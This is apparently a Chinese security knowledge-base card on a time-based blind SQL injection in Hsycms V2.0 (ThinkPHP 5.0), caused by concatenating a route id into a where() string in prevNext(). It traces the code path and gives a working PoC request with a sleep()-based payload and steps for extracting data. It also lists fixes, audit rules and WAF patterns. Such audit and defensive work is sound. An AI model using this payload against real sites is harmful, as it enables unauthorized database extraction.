---
id: web-generic-sqli-thinkphp-prevnext-where-string-id-route-time-blind
title: ThinkPHP5.0 where() 字符串条件拼接注入（Hsycms prevNext）：/news/<id> 路由的 id 拼入 where("id < {$id} ...") 时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp-where-string-prevnext-id-route-injection
tags:
- php
- thinkphp
- sqli
- string-concat
- time-based
- code-audit
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1293
  verified_at: '2026-12-15T06:40:10+08:00'
  notes: 已对照原文及图01-06核对：prevNext where 字符串拼接注入、/news/:id 路由与 payload（响应 10228ms）及 SQL 日志均一致；与 thinkphp-db-where-string-concat-put-id-username 同根因不同 CMS/入口，force append 合理；path web/generic/sqli、domain=web；无赛事名；无 sources。
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp-prevnext-where-string-id-route-time-blind/
draft: false
kb_aliases:
- Hsycms SQL 注入
- prevNext 注入
- ThinkPHP where 字符串条件注入
- 上一篇下一篇 SQL 注入
- where 字符串拼接 sleep 盲注
- /news/:id 路由注入
---

## 一句话结论

Hsycms V2.0（ThinkPHP 5.0）的公共函数 `prevNext($id,$entitle,$one)` 用字符串条件 `where("id < {$id} and nid={$one['nid']} and cid={$one['cid']}")` 拼 SQL，`Show::index()` 又从路由参数 `input('id')` 取 `$id` 传进来（路由由 `Route::rule($v['entitle'].'/:id','index/Show/index')` 动态生成，前台 `/news/<id>` 即文章页）；`$id` 未做任何过滤直接进入字符串 where，把 id 位置改写为 `151) and if(left(version(),1)=5,sleep(1),1) and ( 1=1` 即可闭合括号并以时间盲注拖库（响应 10s 级延迟）。

## 原理

- **ThinkPHP5 `where()` 的字符串条件不参数绑定**：`Db::name()`/`db()` 的 `where('id < 5 and ...')` 这种字符串形式会被当作原始条件片段直接拼进 SQL（相当于 whereRaw）；只有数组/`where('id',$id)` 这类形式才走参数绑定与转义。业务把变量插进字符串条件里，就等于 SQL 注入。
- **注入点**（app/index/common.php）：
  ```php
  function prevNext($id,$entitle,$one){
      $prev = db('article')->field("id,title")->where("id < {$id} and nid={$one['nid']} and cid={$one['cid']}")->order('id desc')->limit('1')->find();
      ...
  ```
  同文件还有 next 一句 `where("id > {$id} and nid=... and cid=...")`；两条都拼 `$id`。
- **调用链**：`app/index/controller/Show.php` 的 `index()`：`$id = input('id'); $one = db('article')->where('id',$id)->find(); ... $data['pn'] = prevNext($id, $navrow['entitle'], $one);`。`$id` 来自路由参数（`/news/:id`），与 `/news/151` 的 `entitle=news`（`sy_nav` 表 entitle 值）对应；只有进入挂 `prevNext` 的分支时才会触发。
- **构造原理**：原 SQL 形如 `SELECT * FROM sy_article WHERE (id < {$id} and nid=N and cid=C) ORDER BY id DESC LIMIT 1`。把 `$id` 写成 `151) and if(left(version(),1)=5,sleep(1),1) and ( 1=1`，拼接后谓词变成 `(id < 151) and if(...) and ( 1=1 and nid=N and cid=C)`，括号平衡、条件成立，`sleep(1)` 按版本/条件生效 → 以响应耗时做布尔/时间盲注。
- **为何不用普通 `where('id', $id)`**：那处 `db('article')->where('id',$id)` 是参数绑定安全的，漏洞在 `prevNext` 的字符串拼接（审计时重点看公共函数里带 `{$var}` 的 where 字符串）。

## 触发条件

- 目标运行 Hsycms V2.0（ThinkPHP 5.0 体系），前台文章路由 `/news/:id` 可达（`install/data/install.lock` 存在时注册 `Route::rule($v['entitle'].'/:id', 'index/Show/index')`）。
- `Show::index()` 按 `$id` 查到文章（`empty($one)` 会 exit），故用存在的文章 id 起手（如 151）。
- 无登录要求（前台）。

## 利用步骤

1. 审计 `app/index/common.php` 的 `prevNext`：`where("id < {$id} and ...")` 字符串拼接；全局搜 `prevNext(` 命中 `app/index/controller/Show.php::index()`。
2. 反向跟 `$id = input('id')`；看 `route/app.php`（或 `route/route.php`）里 `Route::rule($v['entitle'].'/:id', 'index/Show/index')`，从 `sy_nav.entitle` 找文章栏目的路由前缀（原文 `news`）。
3. 访问 `/news/<存在id>` 确认页面正常；再拼 payload：`/news/151) and if(left(version(),1)=5,sleep(1),1) and ( 1=1`，观察响应时间（原文 10228ms）判断 `left(version(),1)=5` 为真 → MySQL 5.x。
4. 把条件换成 `substr(...)/ascii(...)` 等时间盲注，逐位取库名/表名/数据。

## PoC

```
GET /news/151) and if(left(version(),1)=5,sleep(1),1) and ( 1=1 HTTP/1.1
Host: target

# 生成 SQL 近似：
SELECT * FROM `sy_article`
WHERE ( `id` < 151) and if(left(version(),1)=5,sleep(1),1) and ( 1=1 and nid=2 and cid=18 )
ORDER BY `id` DESC LIMIT 1
```

## 变体与关联

- 同源：ThinkPHP5 其它把变量拼进 `where()` 字符串的写法（`where("id != $user_id AND username = '...'")` 等）——同一根因，不同业务入口；审计时用"SSTI/字符串 where"关键词或全局搜 `where(".*{\$` 定位。
- `prevNext` 的 `next` 分支（`id > {$id} ...`）同样可注入。
- 关联的 ThinkPHP where 数组/exp/raw 注入见同目录相关卡。
- 修复对照：`where("id < :id and nid=:nid and cid=:cid")->bind([...])`，或 `where('id','<',$id)` 等参数化写法。

## 检测与防御

- 字符串条件 `where("... $var ...")` 一律改成参数绑定（`bind`/`where('id','<',$id)`）；`input()` 严格取整（`input('id/d')`）。
- 代码审计规则：搜索 `where(` 里含 `{$`/`$` 的字符串拼接；搜索 `db(`/`Db::` 的字符串条件。
- WAF：拦截 `/news/` 后带 `and`/`sleep`/`if(`/括号的路径；对 `id` 做数字校验。
